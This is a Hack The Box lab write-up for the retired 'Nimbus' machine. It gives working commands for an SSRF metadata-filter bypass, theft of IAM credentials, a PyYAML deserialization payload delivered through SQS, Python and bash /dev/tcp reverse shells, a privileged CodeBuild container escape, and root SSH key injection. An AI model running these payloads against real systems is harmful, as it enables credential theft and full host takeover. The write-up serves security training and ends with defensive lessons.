---
title: "Hack The Box — Nimbus"
summary: "Nimbus chains an SSRF metadata bypass, stolen IAM credentials, unsafe YAML in SQS, and a privileged Floci CodeBuild container into root access over SSH."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Hard"
os: "Linux"
solvedAt: 2026-12-29
publishedAt: 2026-12-29
tags:
  - ssrf
  - aws
  - imdsv1
  - sqs
  - unsafe-deserialization
  - codebuild
  - container-escape
  - privilege-escalation
tools:
  - Nmap
  - curl
  - jq
  - AWS CLI
  - Python
  - Boto3
  - Netcat
  - BusyBox
  - OpenSSH
cves: []
htbUrl: "https://app.hackthebox.com/machines/Nimbus"
cover: "/images/writeups/hackthebox/machines/nimbus/cover.png"
coverAlt: "Nimbus machine artwork showing a cloud raining identity symbols inside a red ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box Machine. Before publication, the official Nimbus profile displayed **Writeups Available** and explained that writeups unlock once content is retired. Flags, credential values, private keys, and VPN configuration files are omitted. Use credentials and addresses from your own instance; the screenshots show the lab addresses used during this solve.

## Executive summary

Nimbus exposes a job preview feature that fetches a supplied URL and parses the response as YAML. A decimal representation of the EC2 metadata address bypassed its internal-address filter, while a URL fragment satisfied the `.yaml` suffix check. The reflected response exposed an IAM role and temporary credentials. A public health endpoint identified the AWS API hostname, and the recovered credentials could enumerate the job queue and send messages to it.

The worker deserialized those messages with `yaml.load(..., Loader=yaml.Loader)`. A callback confirmed Python execution, followed by a shell as `worker` inside a container. From there, the internal Floci API allowed CodeBuild project creation. A privileged build using the available Floci image, combined with a Bash function override that bypassed its entrypoint's privilege drop, ran as root with the host's block devices exposed. We supplied a static BusyBox, mounted the host filesystem, added a dedicated SSH public key, and logged directly into `nimbus` as root.

This was an assisted solve with the attack chain already supplied in the machine description. The commands below consolidate the successful session and explain the failed tests. External documentation and the write-up search excerpt that helped identify the Floci image are credited under References; this is not presented as an unaided discovery.

## Target information

| Item | Value |
| --- | --- |
| Target | Nimbus |
| Platform | [Hack The Box](https://app.hackthebox.com/machines/Nimbus) |
| Difficulty | Hard |
| Operating system | Linux |
| Web application | `http://nimbus.htb/` |
| External AWS endpoint | `http://aws.nimbus.htb` |
| Internal emulator endpoint | `http://floci:4566` |
| Queue | `nimbus-jobs` |
| First shell | `worker`, UID 1000, in `/app` |
| Final access | SSH as root on the host |

### Terminal layout and prerequisites

Keep the sessions separate. A terminal that starts as a Netcat listener becomes a **remote shell** after the connection arrives.

| Terminal | Purpose |
| --- | --- |
| A — Kali operator | Nmap, AWS CLI, payload files, key generation, final SSH |
| B — Kali HTTP server | Serve the callback marker, BusyBox, and public key on port 8000 |
| C — worker listener | Port 4444; becomes the unprivileged worker shell |
| D — build listener | Port 4445; becomes the privileged build shell |

On **Kali, terminal A**, set your current machine IP and VPN address. These are the addresses from our run, not permanent values:

```bash
mkdir -p ~/Documents/HackTheBox/Nimbus/{scans,http,tooling}
cd ~/Documents/HackTheBox/Nimbus

export TARGET_IP="10.129.245.218"
export CALLBACK_IP="10.10.15.16"

ip -4 addr show tun0
sudo apt update
sudo apt install -y nmap curl jq awscli netcat-openbsd

printf '\n%s nimbus.htb aws.nimbus.htb\n' "$TARGET_IP" |
  sudo tee -a /etc/hosts
```

Update both addresses before copying commands. If `/etc/hosts` already contains these names with an older target IP, edit those entries instead of adding conflicting duplicates. Exported variables apply only to that terminal and its child processes; they do not automatically appear in another terminal or in a remote shell.

## Enumeration

### Public services and the job submitter

Our full TCP scan used:

```bash
nmap "$TARGET_IP" -T5 -sVC -p- -oA scans/nimbus
```

The relevant results were:

```text
22/tcp open  ssh   OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
80/tcp open  http  nginx 1.24.0 (Ubuntu)
http-title: Did not follow redirect to http://nimbus.htb/
```

The scan also reported a retransmission-cap warning. The two open services were confirmed, but an aggressive scan warning is a reason to retry uncertain ports with a slower timing setting, not proof that no other service can exist.

The home page described an internal scheduler and linked to `/jobs`, `/login`, `/api/v1/health`, and `/docs`. The job page accepted either pasted YAML or a raw URL. Its hint said that internal addresses and metadata endpoints were blocked and that the URL must point to a YAML file.

![Nimbus job submitter showing the raw URL field and the YAML extension requirement](/images/writeups/hackthebox/machines/nimbus/job-submitter.png)

This made the URL fetcher the first useful trust boundary: the application could make requests from a network position we did not have directly.

### Discover the AWS endpoint

On **Kali A**, inspect the linked health endpoint:

```bash
curl -sS http://nimbus.htb/api/v1/health | jq .
```

It returned a healthy status and the same endpoint for queue, scheduler, and storage:

```json
{
  "services": {
    "queue": {"endpoint": "http://aws.nimbus.htb", "status": "ok"},
    "scheduler": {"endpoint": "http://aws.nimbus.htb", "status": "ok"},
    "storage": {"endpoint": "http://aws.nimbus.htb", "status": "ok"}
  },
  "status": "healthy",
  "version": "1.4.2"
}
```

Both `/docs` and `/robots.txt` returned 404 during the solve. The health response supplied the API address without having to guess virtual hosts.

## Initial access

### Bypass the SSRF filter and YAML suffix check

In the browser on Kali, open `http://nimbus.htb/jobs`. All metadata URLs in this section go into **Raw Git URL → Preview Job**, not directly into the browser address bar.

The initial request was:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

It failed with the message that the URL must end in `.yaml` or `.yml`. That response alone did not establish the order or completeness of the address checks.

The following combined bypass succeeded:

```text
http://2852039166/latest/meta-data/iam/security-credentials/#probe.yaml
```

There are two separate parser behaviors here:

1. `2852039166` is the integer form of `169.254.169.254`. The fetcher's network stack accepted it, while the application's filtering did not stop that representation.
2. `#probe.yaml` is a fragment. It makes the submitted string end in `.yaml`, but is not part of the HTTP request path sent to the metadata service.

The preview returned **HTTP 200** and the role name:

```text
nimbus-web-role
```

![Successful metadata request returning the nimbus-web-role IAM role](/images/writeups/hackthebox/machines/nimbus/metadata-role.png)

Fetch the role's temporary credentials using the same form:

```text
http://2852039166/latest/meta-data/iam/security-credentials/nimbus-web-role#probe.yaml
```

The JSON response contained `AccessKeyId`, `SecretAccessKey`, `Token`, and `Expiration`. No IMDSv2 token exchange was required in this lab. Do not copy credential values from another solve: use the credentials issued by your own running instance.

### Load the temporary credentials into AWS CLI

On **Kali A**, save only the JSON from **Raw response** into `creds.json`:

```bash
umask 077
nano creds.json
chmod 600 creds.json
jq empty creds.json && echo 'Valid JSON'

export AWS_ACCESS_KEY_ID="$(jq -er '.AccessKeyId' creds.json)"
export AWS_SECRET_ACCESS_KEY="$(jq -er '.SecretAccessKey' creds.json)"
export AWS_SESSION_TOKEN="$(jq -er '.Token' creds.json)"
export AWS_ENDPOINT_URL="http://aws.nimbus.htb"
export AWS_DEFAULT_REGION="us-east-1"
export AWS_PAGER=""
```

Use the raw JSON with double quotes, not the Python-style dictionary from the **Parsed** panel. Successful `export` commands are silent. `AWS_SESSION_TOKEN` is required along with the access key and secret for these temporary credentials.

We initially tried `us-east-1`; the queue ARN subsequently confirmed it. The identity-document metadata path was not available, so it was not the source of the region in this solve.

### Enumerate the queue and understand the limits

On **Kali A**:

```bash
aws --endpoint-url "$AWS_ENDPOINT_URL" --region "$AWS_DEFAULT_REGION" \
  sqs list-queues --output json
```

Our instance returned:

```json
{
  "QueueUrls": [
    "http://floci:4566/847219365028/nimbus-jobs"
  ]
}
```

Capture the actual queue URL rather than assuming its account number:

```bash
export QUEUE_URL="$(
  aws --endpoint-url "$AWS_ENDPOINT_URL" --region "$AWS_DEFAULT_REGION" \
    sqs list-queues \
    --query "QueueUrls[?ends_with(@, '/nimbus-jobs')] | [0]" \
    --output text
)"
printf '%s\n' "$QUEUE_URL"

aws --endpoint-url "$AWS_ENDPOINT_URL" --region "$AWS_DEFAULT_REGION" \
  sqs get-queue-attributes --queue-url "$QUEUE_URL" \
  --attribute-names All --output json
```

Continue only if `QUEUE_URL` is a real URL, not `None`. Keep the returned internal hostname in the queue identifier; the external service address is still supplied through `--endpoint-url`. This combination worked with the lab emulator.

The queue ARN confirmed `us-east-1`, and the queue was empty when inspected. S3 `ListBuckets`, IAM `ListRolePolicies`, and IAM `ListAttachedRolePolicies` all returned `AccessDenied`. These failures concerned specific operations; they did not invalidate the credentials or establish that every S3 operation was denied. Sending a queue message was tested separately.

### Confirm unsafe YAML execution with a callback

First create a marker file on **Kali A**:

```bash
printf 'ok\n' > http/nimbus-worker
```

Start the server in **Kali B**, and leave it running for the rest of the walkthrough:

```bash
cd ~/Documents/HackTheBox/Nimbus
python3 -m http.server 8000 --bind 0.0.0.0 --directory http
```

On **Kali A**, create and send a YAML message that makes one HTTP request using Python's standard library:

```bash
cat > worker-probe.yaml <<EOF
!!python/object/apply:builtins.exec
- |
  import urllib.request
  urllib.request.urlopen("http://${CALLBACK_IP}:8000/nimbus-worker", timeout=5).read()
EOF

aws --endpoint-url "$AWS_ENDPOINT_URL" --region "$AWS_DEFAULT_REGION" \
  sqs send-message --queue-url "$QUEUE_URL" \
  --message-body file://worker-probe.yaml --output json
```

A returned `MessageId` proves only that SQS accepted the message. The meaningful execution evidence was the request recorded by **Kali B**:

```text
10.129.245.218 - - [...] "GET /nimbus-worker HTTP/1.1" 200 -
```

![The SQS message submission and the resulting HTTP callback from Nimbus](/images/writeups/hackthebox/machines/nimbus/worker-callback.png)

This also confirmed that the worker accepted raw YAML as the message body. If no callback arrives, check the VPN address, listener, outbound connectivity, and message format before concluding that deserialization is safe.

### Open a worker shell

Start the listener in **Kali C**:

```bash
nc -lvnp 4444
```

On **Kali A**, generate a payload that launches the connecting process separately from the worker:

```bash
cat > worker-shell.yaml <<EOF
!!python/object/apply:builtins.exec
- |
  import subprocess, sys
  code = (
      "import os,socket,pty;"
      "s=socket.create_connection(('${CALLBACK_IP}',4444),10);"
      "s.settimeout(None);"
      "[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
      "pty.spawn('/bin/sh')"
  )
  subprocess.Popen([sys.executable, "-c", code], start_new_session=True)
EOF

aws --endpoint-url "$AWS_ENDPOINT_URL" --region "$AWS_DEFAULT_REGION" \
  sqs send-message --queue-url "$QUEUE_URL" \
  --message-body file://worker-shell.yaml --output json
```

After the connection, **terminal C is the worker shell**. Run:

```sh
id
hostname
pwd
cat /app/worker.py
cat /app/requirements.txt
```

The observed identity was `uid=1000(worker) gid=1000(worker)`, the working directory was `/app`, and the hostname was a container ID. The requirements pinned `boto3==1.34.0` and `pyyaml==6.0.1`.

The critical worker code was:

```python
def handle_message(body):
    print(f"[worker] received message ({len(body)} bytes)", flush=True)
    job = yaml.load(body, Loader=yaml.Loader)
    if not isinstance(job, dict):
        print("[worker] message did not parse to a dict, skipping", flush=True)
        return
```

The dictionary check happens **after** deserialization. Our Python function is invoked while `yaml.load` constructs objects, before that check can reject the resulting value. The worker also supports a `script` field for ordinary jobs; that is another reason queue submission must be treated as a sensitive capability. Our tested foothold used the unsafe loader.

## Privilege escalation

### Reach CodeBuild through the internal endpoint

In **worker shell C**:

```sh
printenv | sort | grep -Ei 'ENDPOINT|REGION|QUEUE|BUCKET|FLOCI|CODEBUILD'
python3 -c 'import socket; print(socket.gethostbyname("floci"))'
```

The worker used the external AWS hostname in its environment, but `floci` resolved internally to `172.18.0.2`. We tested CodeBuild directly at `http://floci:4566`:

```sh
python3 - <<'PY'
import boto3
import json
from botocore.config import Config

cb = boto3.client(
    "codebuild",
    endpoint_url="http://floci:4566",
    region_name="us-east-1",
    config=Config(connect_timeout=3, read_timeout=10,
                  retries={"max_attempts": 0}),
)
print(json.dumps(cb.list_projects(), indent=2, default=str))
PY
```

This returned HTTP 200 with `"projects": []`. The empty list was not a dead end: project creation was the next permission to test. These calls use the credentials Boto3 finds inside the worker container. We did not need to copy our Kali credential file into it.

### Create a privileged diagnostic build

Floci's CodeBuild implementation launches Docker containers. In this lab, a project with `privilegedMode: true` was accepted. We selected `floci/floci:latest`, which proved available on this host. It was initially a candidate, not an image name established through a Docker inventory. Do not assume the same tag is cached in a different deployment.

The Floci image's Bash entrypoint normally drops privileges after detecting UID 0. A project environment variable named `BASH_FUNC_id%%` can import an `id` function into Bash. Returning `1000` from that function makes the entrypoint skip its root-only privilege-drop branch. **This does not change the process's actual UID.** Use `command id` to bypass the function when verifying privileges.

Start a listener in **Kali D**:

```bash
nc -lvnp 4445
```

In **worker shell C**, set the callback IP again; this is a different environment from Kali A:

```sh
export CALLBACK_IP="10.10.15.16"
```

Update it to your VPN address, then run this complete block. It derives the account number from the worker's queue URL and saves the build ID for the next step:

```sh
python3 - <<'PY'
import boto3
import json
import os
import time
import yaml
from pathlib import Path
from urllib.parse import urlparse
from botocore.config import Config

cb = boto3.client(
    "codebuild", endpoint_url="http://floci:4566", region_name="us-east-1",
    config=Config(connect_timeout=3, read_timeout=15,
                  retries={"max_attempts": 0}),
)
account = urlparse(os.environ["QUEUE_URL"]).path.strip("/").split("/")[0]
if not (account.isdigit() and len(account) == 12):
    raise SystemExit("Read the account number from your QueueArn first")
callback = os.environ["CALLBACK_IP"]
name = "nimbus-probe-" + str(int(time.time()))
command = (
    "bash -c '{ command id; cat /proc/partitions; "
    "ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null; "
    f"}} > /dev/tcp/{callback}/4445 2>&1'"
)
spec = yaml.safe_dump({
    "version": 0.2,
    "phases": {"build": {"commands": [command]}},
})

cb.create_project(
    name=name,
    source={"type": "NO_SOURCE", "buildspec": spec},
    artifacts={"type": "NO_ARTIFACTS"},
    serviceRole=f"arn:aws:iam::{account}:role/nimbus-web-role",
    environment={
        "type": "LINUX_CONTAINER",
        "image": "floci/floci:latest",
        "computeType": "BUILD_GENERAL1_SMALL",
        "privilegedMode": True,
        "environmentVariables": [{
            "name": "BASH_FUNC_id%%",
            "value": "() { echo 1000; }",
            "type": "PLAINTEXT",
        }],
    },
)
print("Project:", name, flush=True)
build = cb.start_build(projectName=name)["build"]
Path("/tmp/nimbus-build-id").write_text(build["id"])
print("Build:", build["id"], flush=True)
time.sleep(3)
print(json.dumps(cb.batch_get_builds(ids=[build["id"]]),
                 indent=2, default=str))
PY
```

The connection to **Kali D** printed:

```text
uid=0(root) gid=0(root) groups=0(root)
major minor  #blocks  name
   8     0   11534336 sda
   8     1       1024 sda1
   8     2     262144 sda2
   8     3    1048576 sda3
   8     4   10221551 sda4
```

This established root execution **inside the privileged build container**, with block devices visible. It did not yet establish a root login on the host. A `FAILED` build status alone is not enough to dismiss a received callback: inspect the phase output and the actual evidence. Conversely, an `IN_PROGRESS` response alone does not prove execution.

### Open an interactive build shell

The diagnostic connection ends when its commands finish. Restart the listener in **Kali D**:

```bash
nc -lvnp 4445
```

In **worker shell C**, reuse the project with a different buildspec:

```sh
python3 - <<'PY'
import boto3
import os
import yaml
from pathlib import Path

cb = boto3.client("codebuild", endpoint_url="http://floci:4566",
                  region_name="us-east-1")
previous_id = Path("/tmp/nimbus-build-id").read_text().strip()
previous = cb.batch_get_builds(ids=[previous_id])["builds"][0]
callback = os.environ["CALLBACK_IP"]
spec = yaml.safe_dump({
    "version": 0.2,
    "phases": {"build": {"commands": [
        f"bash -c 'exec bash -i >& /dev/tcp/{callback}/4445 0>&1'"
    ]}},
})
build = cb.start_build(projectName=previous["projectName"],
                       buildspecOverride=spec)["build"]
Path("/tmp/nimbus-shell-build-id").write_text(build["id"])
print("Build:", build["id"])
PY
```

**Terminal D is now the privileged build shell.** Its `cannot set terminal process group` and `no job control` messages are expected for this connection and do not prevent the following commands:

```bash
command id
```

Keep the worker shell open as well. The build remains active while the interactive command runs.

### Supply the missing filesystem tools

The build image did not contain `blkid` or `mount`. A static BusyBox supplied the missing tools. In the actual session we installed `busybox-static` on Kali; that package replaced the dynamic `busybox` package. The extraction approach below obtains the same tool without replacing Kali's installed package.

On **Kali A**, download and unpack it into the working directory:

```bash
mkdir -p tooling
(
  cd tooling
  apt download busybox-static
  dpkg-deb --extract ./busybox-static_*.deb unpacked
)

BUSYBOX_PATH="$(find tooling/unpacked -type f -name busybox -print -quit)"
test -n "$BUSYBOX_PATH" && cp "$BUSYBOX_PATH" http/busybox
file http/busybox
curl -I http://127.0.0.1:8000/busybox
```

The binary must be statically linked and match the target architecture; our Kali and target were both x86-64. The HTTP check must return 200. If that directory already contains several `.deb` versions, pass one exact filename to `dpkg-deb` instead of the wildcard.

The server in **Kali B** already serves `http/`. Do not start a second server on port 8000. We lost time in the live session because the original server was serving another directory, producing a 404 for `/busybox`.

In **privileged shell D**, set your callback address and download the binary with Bash's TCP support. This avoids relying on curl or wget being installed in the minimal image:

```bash
export CALLBACK_IP="10.10.15.16"
mkdir -p /tmp/nimbus-tools

exec 3<>/dev/tcp/${CALLBACK_IP}/8000
printf 'GET /busybox HTTP/1.0\r\nHost: %s\r\n\r\n' "$CALLBACK_IP" >&3

IFS= read -r response_status <&3
printf '%s\n' "$response_status"
while IFS= read -r header <&3; do
    [ "$header" = $'\r' ] && break
done

if [[ "$response_status" == *" 200 "* ]]; then
    cat <&3 > /tmp/nimbus-tools/busybox
    chmod 700 /tmp/nimbus-tools/busybox
else
    echo 'Download failed: check the HTTP server directory'
fi
exec 3<&-
exec 3>&-

/tmp/nimbus-tools/busybox --help
```

Only proceed after HTTP 200 and a working BusyBox help screen. Name the executable **`busybox`**: saving it as `nimbus-busybox` caused `applet not found`, because BusyBox dispatches based on its invocation name. That error was not a corrupt download.

### Mount and identify the host filesystem

In **privileged shell D**, inspect existing mounts:

```bash
grep -E 'sda4|/mnt/nimbus-host' /proc/mounts
```

The output showed `/dev/sda4` backing `/app/data` and the container's `/etc/hosts`, `/etc/hostname`, and `/etc/resolv.conf`, all as ext4 with `rw` access. Our earlier `ro,noload` attempt returned `Device or resource busy`. Mounting with `rw` succeeded in the observed environment:

```bash
mkdir -p /mnt/nimbus-host

/tmp/nimbus-tools/busybox mount -t ext4 -o rw \
  /dev/sda4 /mnt/nimbus-host && {
    grep ' /mnt/nimbus-host ' /proc/mounts
    cat /mnt/nimbus-host/etc/hostname
    cat /mnt/nimbus-host/etc/os-release
    cat /mnt/nimbus-host/etc/fstab
    ls -ld /mnt/nimbus-host/root
}
```

The decisive results were:

```text
/dev/sda4 /mnt/nimbus-host ext4 rw,relatime,errors=remount-ro 0 0
nimbus
PRETTY_NAME="Ubuntu 24.04.4 LTS"

/dev/sda4  /       ext4  errors=remount-ro  0 1
/dev/sda2  /boot   ext4  defaults           0 2
/dev/sda3  none    swap  sw                 0 0
```

The hostname and `fstab` confirmed that we had mounted the host's root filesystem, not merely a data partition or the container overlay. Do not substitute a different disk based only on its size, and do not unmount the existing application or container configuration mounts.

### Add a dedicated key and connect directly to the host

On **Kali A**, generate a separate key for this lab. Serve only its public half:

```bash
if [ ! -e nimbus_htb_key ]; then
    ssh-keygen -t ed25519 -f nimbus_htb_key \
      -N '' -C 'nimbus-htb-ilias'
fi

cp nimbus_htb_key.pub http/nimbus-access.pub
curl -fsS http://127.0.0.1:8000/nimbus-access.pub
```

In **privileged shell D**, fetch that public key and append it to the host's root account, preserving existing entries:

```bash
/tmp/nimbus-tools/busybox wget -O /tmp/nimbus-access.pub \
  "http://${CALLBACK_IP}:8000/nimbus-access.pub"

if grep -q '^ssh-ed25519 ' /tmp/nimbus-access.pub; then
    mkdir -p /mnt/nimbus-host/root/.ssh
    touch /mnt/nimbus-host/root/.ssh/authorized_keys

    grep -qxF "$(cat /tmp/nimbus-access.pub)" \
      /mnt/nimbus-host/root/.ssh/authorized_keys ||
      printf '\n%s\n' "$(cat /tmp/nimbus-access.pub)" \
        >> /mnt/nimbus-host/root/.ssh/authorized_keys

    chown 0:0 /mnt/nimbus-host/root/.ssh \
      /mnt/nimbus-host/root/.ssh/authorized_keys
    chmod 700 /mnt/nimbus-host/root/.ssh
    chmod 600 /mnt/nimbus-host/root/.ssh/authorized_keys
    /tmp/nimbus-tools/busybox sync
else
    echo 'Invalid public key: nothing added'
fi
```

Now connect from **Kali A**:

```bash
ssh -i ./nimbus_htb_key -o IdentitiesOnly=yes root@"$TARGET_IP"
```

In the **new SSH session**:

```bash
id
hostname
cat /root/root.txt
find /home -maxdepth 3 -type f -name user.txt -print -exec cat {} \;
```

The prompt was `root@nimbus`, and both flags were read. The user flag was under `/home/marcus/user.txt`. Their values are intentionally omitted. A direct SSH session to the target, with hostname `nimbus`, distinguishes the final result from the earlier root shell inside the build container.

### Cleanup after recording the result

The following cleanup is provided for reproductions; it was not part of the captured success transcript. Keep the sessions open until the host checks are complete.

In the **host SSH session**, remove only the dedicated key line identified by its unique comment:

```bash
sed -i '/ nimbus-htb-ilias$/d' /root/.ssh/authorized_keys
```

This removes future access through that key without terminating the current SSH session. In **privileged build shell D**, release only the mount we created, then exit the build shell:

```bash
cd /
/tmp/nimbus-tools/busybox sync
/tmp/nimbus-tools/busybox umount /mnt/nimbus-host
exit
```

In **worker shell C**, stop the interactive build if necessary and delete the test project:

```sh
python3 - <<'PY'
import boto3
from pathlib import Path

cb = boto3.client("codebuild", endpoint_url="http://floci:4566",
                  region_name="us-east-1")
build_id = Path("/tmp/nimbus-shell-build-id").read_text().strip()
build = cb.batch_get_builds(ids=[build_id])["builds"][0]
if build.get("buildStatus") == "IN_PROGRESS":
    cb.stop_build(id=build_id)
cb.delete_project(name=build["projectName"])
print("Removed project:", build["projectName"])
PY
```

Close the worker connection, stop the Kali HTTP server, and remove temporary credentials and lab keys when no longer needed. Resetting or terminating your HTB instance provides a clean lab state; deleting a CodeBuild project alone should not be assumed to erase all build history or runtime artifacts.

## What did not work

| Attempt or symptom | Observed result | How it changed the approach |
| --- | --- | --- |
| Plain metadata URL without a YAML suffix | URL-extension error | Combined decimal IPv4 with `#probe.yaml` |
| Metadata user-data and instance identity document | No useful data; identity request explicitly returned 404 | Used the public health endpoint and the queue ARN |
| `/docs` and `/robots.txt` | 404 | Followed the working `/api/v1/health` link |
| S3 bucket listing | `AccessDenied` | Continued with the permitted SQS operations |
| IAM inline and attached policy listing | `AccessDenied` | Investigated the worker and internal endpoint instead |
| Internal CodeBuild listing | HTTP 200, empty project list | Tested creation of a new project |
| `blkid` and `mount` in the build image | Commands not found | Supplied static BusyBox from Kali |
| A second HTTP server on port 8000 | Address already in use | Kept one server and put files in its served directory |
| Fetching `/busybox` from the wrong directory | HTTP 404 | Checked the server root and verified HTTP 200 before execution |
| Executable named `nimbus-busybox` | `applet not found` | Used the basename `busybox` |
| Mounting `/dev/sda4` with `ro,noload` | `Device or resource busy` | Inspected existing `rw` mounts; the subsequent `rw` mount succeeded |

An empty project list, a silent `export`, and a shell without job control were not exploitation failures. Each needed to be interpreted according to what that operation actually proves.

## Attack path

1. Identify the web scheduler and its server-side URL preview.
2. Combine decimal IPv4 notation with a YAML-looking fragment to reach IMDSv1.
3. Recover temporary credentials for `nimbus-web-role`.
4. Discover `aws.nimbus.htb` through the public health endpoint and enumerate SQS.
5. Send unsafe YAML to `nimbus-jobs`; verify a callback and obtain the worker shell.
6. Reach internal Floci and create a privileged CodeBuild project.
7. Override Bash's `id` function so the image entrypoint retains root privileges.
8. Use static BusyBox to mount the host filesystem and append a dedicated public key.
9. Connect over SSH as root on `nimbus` and read the flags.

## Lessons learned

- **Validate the destination that will actually be contacted.** A string filter missed an alternative IPv4 representation, while a fragment fooled the extension check. Parse URLs consistently, enforce allowed destinations, and restrict outbound access to metadata and internal services.
- **Do not treat metadata credentials as a harmless intermediate result.** Temporary sessions still grant the role's capabilities until they expire. IMDSv2 and network controls reduce exposure, but application egress and least-privilege permissions remain necessary.
- **A type check after deserialization is too late.** `yaml.Loader` constructed Python objects before the worker checked for a dictionary. Use a safe loader and validate the job schema; do not accept arbitrary Python scripts from an untrusted queue producer.
- **Separate queue producers, workers, and build administration.** In this instance the worker could reach an internal control plane that accepted project creation. Service reachability and effective permissions should be verified at each boundary.
- **Privileged builds can compromise the host.** Root in a normal container is not automatically host root, but exposed block devices and mount capabilities supplied the missing path here. Run builds on isolated workers without these host capabilities.
- **An imported shell function can alter an entrypoint's decisions.** The spoofed `id` output concealed the real UID from the privilege-drop check. Establish the container user at the runtime level and avoid trusting attacker-controlled environment functions in startup logic.
- **Verify outcomes separately.** Queue acceptance, a callback, container UID 0, host filesystem access, and direct host SSH are distinct milestones. The diagnostics made it possible to tell which boundary had actually been crossed.

## References

- [Official Nimbus machine profile](https://app.hackthebox.com/machines/Nimbus) — machine description and publication eligibility. The visible **Writeups Available** indicator and its retirement explanation were checked before this article was added to the site.
- [AWS: IAM role credentials in instance metadata](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-security-credentials.html).
- [AWS CLI: SQS SendMessage](https://docs.aws.amazon.com/cli/latest/reference/sqs/send-message.html).
- [PyYAML documentation](https://pyyaml.org/wiki/PyYAMLDocumentation) — loader behavior and Python object tags.
- [Floci CodeBuild documentation](https://floci.io/floci/services/codebuild/) and [CodeBuild runner source, version 2.6.0](https://github.com/floci-io/floci/blob/2.6.0/src/main/java/io/floci/aws/services/codebuild/CodeBuildRunner.java). These explain the implementation family; the exact deployed version was not fingerprinted. Current releases may enforce controls absent from this lab.
- [Boto3 CodeBuild API](https://docs.aws.amazon.com/boto3/latest/reference/services/codebuild.html).
- [BusyBox documentation](https://busybox.net/downloads/BusyBox.html) and [Linux mount(2)](https://man7.org/linux/man-pages/man2/mount.2.html).
- [HTB: Nimbus — WPS](https://www.worldprogramming.org/posts/htb-nimbus-5jd8sx) — an excerpt surfaced during a Floci search and suggested using the existing `floci/floci` image. The full article was not opened during the solve. The shell commands, troubleshooting, and success evidence above come from our own assisted session.
